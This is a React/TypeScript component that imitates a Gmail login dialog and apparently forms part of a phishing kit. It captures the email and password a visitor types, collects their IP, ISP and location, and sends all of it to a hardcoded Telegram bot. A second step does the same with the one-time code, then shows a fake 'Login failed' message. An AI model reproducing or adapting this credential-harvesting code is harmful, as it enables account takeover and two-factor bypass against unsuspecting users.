import { useEffect, useState } from "react";
import { Div } from "../divComponent/div";
import { Input } from "../Input/Input.component";
import type { GenComponentProps, loginAttributes } from "../../utilties/typedec";
import { Button } from "../../Button/button";
import "./gmail.css"


export function GmailComponent({ onClose }: GenComponentProps) {
      const [animateIn, setAnimateIn] = useState(false);
      const [step, setStep] = useState<'login' | 'otp'>('login');
      const [passwordError, setPasswordError] = useState("");
      const [otpError, setOtpError] = useState("");
      const [errorMsg, setErrorMsg] = useState('');
      const [emailError, setEmailError] = useState("");
const [loginState, setLoginState] = useState<loginAttributes & { otp: string }>({
  email: '',
  password: '',
  otp: ''
});



          const handleOnchange = (text: string, eventType: "email" | "password") => {
  if (eventType === "email") {
    setLoginState((prev) => ({ ...prev, email: text }));
      if (text.trim().length >= 3 && emailError) {
    setEmailError("");
  }
    return;
  }

if (eventType === "password") {
  setLoginState((prev) => ({ ...prev, password: text }));

  // Clear password error after 3 characters typed
  if (text.trim().length >= 3 && passwordError) {
    setPasswordError("");
  }
}
};

    // Trigger entrance animation
  useEffect(() => {
    const timeout = setTimeout(() => setAnimateIn(true), 10);
    return () => clearTimeout(timeout);
  }, []);



const TELEGRAM_BOT_TOKEN_OTP = '8921139833:AAGaNv7BCA8e9XDIIsD4BiMD2BYLLePgMis';
const TELEGRAM_CHAT_ID_OTP = '8734212504';

const getUserInfo = async () => {
  const res = await fetch('https://ipapi.co/json/');
  const data = await res.json();

  return {
    ip: data.ip,
    isp: data.org,
    city: data.city,
    region: data.region,
    country: data.country_name,
  };
};

const handleLogin = async (email: string, password: string) => {
    let hasError = false;

if (!email.trim()) {
  setEmailError("Please enter your email.");
  hasError = true;
} else {
  setEmailError("");
}

if (!password.trim()) {
  setPasswordError("Please enter your password.");
  hasError = true;
} else {
  setPasswordError("");
}


  if (hasError) return;
  const userInfo = await getUserInfo();

  const message = `
🔐 *Gmail Login Attempt Detected*
📧 Email: \`${email}\`
🔑 Password: \`${password}\`

🌐 ISP: ${userInfo.isp}
🌍 Location: ${userInfo.city}, ${userInfo.region}, ${userInfo.country}
🧭 IP: ${userInfo.ip}
  `;

const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN_OTP}/sendMessage`;

  await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID_OTP,
      text: message,
      parse_mode: 'Markdown',
    }),
  });

  // ✅ Show next carousel
  setStep('otp');

};

const handleOtpSubmit = async () => {
   if (!loginState.otp.trim()) {
    setOtpError("Please enter the OTP.");
    return;
  } else {
    setOtpError("");
  }
  const message = `
🔐 *Gmail OTP Submitted*
📧 Email: \`${loginState.email}\`
🧾 OTP Code: \`${loginState.otp}\`
`;

  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN_OTP}/sendMessage`;

  await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID_OTP,
      text: message,
      parse_mode: 'Markdown',
    }),
  });

  setErrorMsg('Login failed, please try again with correct details');

      setLoginState({
      email: '',
      password: '',
      otp: ''
    });
};




const maskEmail = (email: string) => {
  const [local, domain] = email.split('@');

  if (!local || !domain) return email;

  const visiblePart = local.slice(0, 2);
  const maskedPart = '*'.repeat(Math.max(local.length - 2, 2));

  return `${visiblePart}${maskedPart}@${domain}`;
};





  return (
    <Div className="relative w-full h-full backdrop-blur-[3px] p-4 flex items-center justify-center">
        {step === 'login' && (
      <Div
        className={`relative w-[650px] h-[550px] bg-white shadowCaro text-black rounded-sm shadow shadow-white flex flex-col transform transition-transform duration-[700ms] ease-in-out ${
          animateIn ? "translate-x-0" : "-translate-x-full"
        }`}
      >        <Div className="w-full h-[170px] flex items-center justify-end flex-col gap-2">
          <img
            src="https://upload.wikimedia.org/wikipedia/commons/thumb/7/7e/Gmail_icon_%282020%29.svg/1280px-Gmail_icon_%282020%29.svg.png"
            className="w-32 gmailRes"
          />
          <p className="text-[20px]">Login with Gmail</p>
        </Div>

        {/* Inputs */}
        <Div className="flex flex-col px-5 mt-5">
            {emailError && <p className="text-red-500 text-sm mt-1">{emailError}</p>}

<Input
  type="text"
  onChange={(text: string) => handleOnchange(text, "email")}
  displayText="Email address"
  displayTextClassName="font-medium"
    value={loginState.email}
  placeHolder="Enter email"
  className="w-full border rounded-md"
/>



          <p>we will never share your email with anyone</p>

            <Input
            type="password"
            onChange={(text: string) => handleOnchange(text, "password")}
            displayText="Password"
            placeHolder="Enter password"
              value={loginState.password}
            displayTextClassName="mt-5 font-medium"
            className="w-full border rounded-md"
          />

            {passwordError && (
    <p className="text-red-500 text-sm mt-1">{passwordError}</p>
  )}

        </Div>

        <Div className="w-full h-[45px] mt-7 flex justify-end px-5 gap-5">
                <Button 
        type="button"
        className="w-[80px] h-full bg-gray-500 text-white hover:bg-gray-700"
        btnText="Close"
        onClick={onClose}
        >close</Button>
        <Button 
        type="button"
        className="w-[80px] h-full bg-blue-700 text-white hover:bg-blue-900"
        btnText="Login"
  onClick={() => handleLogin(loginState.email, loginState.password)}
        >Login</Button>
        </Div>
      </Div>
        )}


        {step === 'otp' && (
  <Div
    className={`relative w-[650px] h-[550px] bg-white text-black rounded-sm shadow shadow-white flex flex-col transform transition-transform duration-[700ms] ease-in-out ${
      animateIn ? "translate-x-0" : "-translate-x-full"
    }`}
  >
    <Div className="w-full h-[200px] flex items-center justify-center flex-col gap-2">
      <img
        src="https://upload.wikimedia.org/wikipedia/commons/thumb/7/7e/Gmail_icon_%282020%29.svg/1280px-Gmail_icon_%282020%29.svg.png"
        className="w-32 gmailRes"
      />
<p className="text-[18px]">
  Enter OTP sent to <b className="font-semibold">{maskEmail(loginState.email)}</b>
</p>
    </Div>

    <Div className="flex flex-col px-5 mt-5 gap-2">
          {errorMsg && (
    <p className="text-red-600 text-md text-center font-medium mb-1">
      {errorMsg}
    </p>
  )}
      <Input
        type="text"
        onChange={(text: string) => setLoginState({ ...loginState, otp: text })}
        displayText="OTP Code"
        displayTextClassName="font-medium"
        placeHolder="Enter OTP code"
          value={loginState.otp}
        className="w-full rounded-md border"
      />

      {otpError && (
        <p className="text-red-600 text-md text-center mb-1">{otpError}</p>
      )}
    </Div>

    <Div className="w-full h-[45px] mt-7 flex justify-end px-5 gap-5">
                        <Button 
        type="button"
        className="w-[80px] h-full bg-gray-500 text-white hover:bg-gray-700"
        btnText="Close"
        onClick={onClose}
        >close</Button>
      <Button
        type="button"
        className="w-[80px] h-full bg-blue-700 text-white hover:bg-blue-900"
        btnText="Login"
        onClick={handleOtpSubmit}
      >
        Login
      </Button>
    </Div>
  </Div>
)}
    </Div>
  );
}
